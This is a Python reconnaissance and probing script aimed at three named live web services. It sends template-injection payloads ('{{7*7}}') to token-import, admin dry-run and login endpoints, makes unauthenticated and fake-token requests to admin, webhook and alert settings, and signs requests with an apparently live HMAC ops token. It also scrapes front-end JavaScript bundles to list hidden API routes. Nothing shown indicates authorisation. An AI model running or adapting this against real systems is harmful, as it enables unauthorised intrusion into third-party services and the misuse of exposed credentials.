import json, time, ssl, hmac, hashlib, urllib.request, urllib.error, socket
socket.setdefaulttimeout(25)
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36"
CTX = ssl.create_default_context(); CTX.check_hostname=False; CTX.verify_mode=ssl.CERT_NONE
out = open("i245814_out.txt","w")
def log(*a):
    s = " ".join(str(x) for x in a)
    print(s, flush=True); out.write(s+"\n"); out.flush()
def req(method, url, body=None, headers=None, timeout=25):
    h = {"User-Agent": UA, "Accept": "*/*"}
    if headers: h.update(headers)
    data = None
    if body is not None:
        data = body.encode() if isinstance(body,str) else json.dumps(body).encode()
        h.setdefault("Content-Type","application/json")
    r = urllib.request.Request(url, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=timeout, context=CTX) as resp:
            b = resp.read().decode("utf-8","replace")
            return resp.status, dict(resp.headers), b
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read().decode("utf-8","replace")
    except Exception as e:
        return -1, {}, repr(e)[:200]
def show(tag, method, url, body=None, headers=None):
    st, hh, b = req(method, url, body, headers)
    log("### %s %s %s -> %s len=%d" % (tag, method, url, st, len(b)))
    log("   ", (b[:400]).replace("\n"," "))
    return st, b

# ===== A. g.hotkey.top import-tokens / notification surface =====
G = "https://g.hotkey.top"
show("A1","POST",G+"/api/accounts/import-tokens", {"text": json.dumps({"refresh_token":"x","client_id":"y","client_secret":"z"}), "on_existing":"skip"})
show("A2","POST",G+"/api/accounts/import-tokens", {"text": json.dumps({"refresh_token":"x","client_id":"y","client_secret":"z"}), "on_existing":"skip"}, {"Authorization":"Bearer vks_aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"})
show("A3","POST",G+"/api/accounts/import-tokens", "not-json-at-all", {"Authorization":"Bearer vks_aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"})
show("A4","POST",G+"/api/accounts/import-tokens", {"text": "{{7*7}}", "on_existing":"update"}, {"Authorization":"Bearer vks_"})
show("A5","GET",G+"/api/webhook-settings", None, {"Origin":"https://g.hotkey.top","Referer":"https://g.hotkey.top/"})
show("A6","POST",G+"/api/webhook-settings/test", {"url":"https://example.com"}, {"Origin":"https://g.hotkey.top","Referer":"https://g.hotkey.top/"})
show("A7","GET",G+"/api/alert-settings", None, {"Origin":"https://g.hotkey.top","Referer":"https://g.hotkey.top/"})
show("A8","GET",G+"/api/announcement/latest")

# ===== B. 1keys.ai templates / dry-run =====
K = "https://1keys.ai"
show("B1","POST",K+"/api/admin/vendor-targets/dry-run", {"driver":"http_template_universal","settings_json":{"create_body_tpl":"{\"k\":\"{{7*7}}\"}"},"test_live":False})
show("B2","POST",K+"/api/admin/vendor-targets/parse-curl", {"curl":"curl http://x/"})
show("B3","GET",K+"/api/blame-api")
show("B4","GET",K+"/api/billing-meter")
show("B5","POST",K+"/api/user/vendors/vt/credentials", {"raw_text":"{}"})
show("B6","POST",K+"/api/auth/direct", {"token":"{{7*7}}"})
show("B7","GET",K+"/api/auth/me")

# ===== C. richguyone signed (HMAC) =====
TOKEN = "rg_ops_live_727cc1ab2954bb50fe192fe9"
def signed(method, path, body=None):
    ts = str(int(time.time())); sp = path.split("?")[0]
    sig = hmac.new(TOKEN.encode(), ("%s\n%s\n%s"%(method,sp,ts)).encode(), hashlib.sha256).hexdigest()
    hd = {"X-Ops-Token":TOKEN,"X-Ops-Timestamp":ts,"X-Ops-Signature":sig}
    return req(method, "https://richguyone.com"+path, body, hd)
def sshow(tag, method, path, body=None):
    st, hh, b = signed(method, path, body)
    log("### %s signed %s %s -> %s len=%d" % (tag, method, path, st, len(b)))
    log("   ", (b[:300]).replace("\n"," "))
    return st, b
sshow("C1","GET","/api/v1/vault/channels?limit=1")
sshow("C2","GET","/api/alert-settings")
sshow("C3","GET","/api/v1/alert-settings")
sshow("C4","GET","/api/v1/templates")
sshow("C5","GET","/api/v1/alert-templates")
sshow("C6","GET","/api/v1/notifications")
sshow("C7","GET","/api/v1/webhook-settings")
sshow("C8","GET","/api/v1/settings/notifications")
sshow("C9","GET","/api/v1/vault/templates")
sshow("C10","GET","/api/v1/alerts")
show("C11","GET","https://richguyone.com/api/alert-settings")

# ===== D. k.hotkey.top notification =====
show("D1","GET","https://k.hotkey.top/api/settings/notifications")
show("D2","GET","https://k.hotkey.top/api/auth/me")

# ===== E. richguyone home + chunk list =====
st, hh, b = req("GET","https://richguyone.com/")
log("### E1 richguyone / ->", st, len(b))
import re
chunks = sorted(set(re.findall(r"/_next/static/[^\"'\\]+\.js", b)))
log("chunks", len(chunks), chunks[:40])
for c in chunks[:30]:
    st2, h2, b2 = req("GET","https://richguyone.com"+c)
    if st2 == 200:
        hits = sorted(set(re.findall(r"/api/[a-zA-Z0-9_\-/{}]+", b2)))
        log("CHUNK", c, len(b2), "apis:", hits[:60])
        for kw in ["模板","template","alert"]:
            if kw in b2: log("   kw", kw, "in", c)
log("DONE")
out.close()
